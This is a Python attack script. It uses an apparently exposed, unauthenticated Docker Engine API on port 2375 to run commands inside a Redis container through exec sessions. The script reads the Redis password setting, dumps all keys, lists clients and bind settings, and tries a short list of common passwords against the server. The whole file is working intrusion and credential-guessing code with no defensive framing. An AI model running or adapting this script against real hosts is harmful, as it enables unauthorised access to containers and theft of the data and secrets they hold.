#!/usr/bin/env python3
"""Docker exec into Redis container - working version"""
import os
import json, urllib.request, time

BASE = os.environ.get("DOCKER_API_BASE", "http://127.0.0.1:2375")
FULL_REDIS = "b5e2c40ba628e3a51fcfb96bbf8b60a7ded60c8c9c8231ed0ff30c8bfefac6cc"

def api(method, path, data=None):
    req = urllib.request.Request(f"{BASE}{path}", method=method)
    if data is not None:
        body = json.dumps(data)
        req.data = body.encode()
        req.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            return r.read()
    except urllib.error.HTTPError as e:
        return f"HTTPERR:{e.code}:{e.read()[:300]}".encode()
    except Exception as e:
        return str(e).encode()

def exec_cmd(container_id, cmd):
    cid = container_id
    create = api("POST", f"/containers/{cid}/exec", {"Cmd": cmd, "AttachStdout": True, "AttachStderr": True})
    try:
        eid = json.loads(create)["Id"]
    except:
        return create.decode("utf-8","replace")
    time.sleep(0.5)
    start_body = json.dumps({"Detach": False, "Tty": False}).encode()
    req = urllib.request.Request(f"{BASE}/exec/{eid}/start", data=start_body, method="POST")
    req.add_header("Content-Type", "application/json")
    try:
        resp = urllib.request.urlopen(req, timeout=10)
        raw = resp.read()
    except urllib.error.HTTPError as e:
        return f"START_ERR:{e.code}:{e.read()[:300]}"

    out = []
    pos = 0
    while pos + 8 <= len(raw):
        sid = raw[pos]
        plen = int.from_bytes(raw[pos+4:pos+8], 'big')
        if pos+8+plen > len(raw): break
        payload = raw[pos+8:pos+8+plen]
        if sid in (0, 1):
            out.append(payload.decode("utf-8", errors="replace"))
        elif sid == 2:
            out.append(f"[ERR]{payload.decode('utf-8', errors='replace')}")
        pos += 8 + plen
    return "".join(out)

# AUTH check
print("=== CONFIG GET requirepass ===")
print(exec_cmd(FULL_REDIS, ["redis-cli", "CONFIG", "GET", "requirepass"]))

print("\n=== DBSIZE ===")
print(exec_cmd(FULL_REDIS, ["redis-cli", "DBSIZE"]))

print("\n=== KEYS * (db 0) ===")
print(exec_cmd(FULL_REDIS, ["redis-cli", "KEYS", "*"]))

print("\n=== INFO keyspace ===")
print(exec_cmd(FULL_REDIS, ["redis-cli", "INFO", "keyspace"]))

print("\n=== CLIENT LIST ===")
print(exec_cmd(FULL_REDIS, ["redis-cli", "CLIENT", "LIST"]))

print("\n=== CONFIG GET bind ===")
print(exec_cmd(FULL_REDIS, ["redis-cli", "CONFIG", "GET", "bind"]))

print("\n=== REDIS-CLI AUTH admin123 + KEYS (try common passwords) ===")
for pw in ["", "admin", "password", "redis", "123456", "root"]:
    result = exec_cmd(FULL_REDIS, ["redis-cli", "-a", pw, "KEYS", "*"])
    if result and "NOAUTH" not in result and "ERR" not in result.upper():
        print(f"Password '{pw}': {result}")
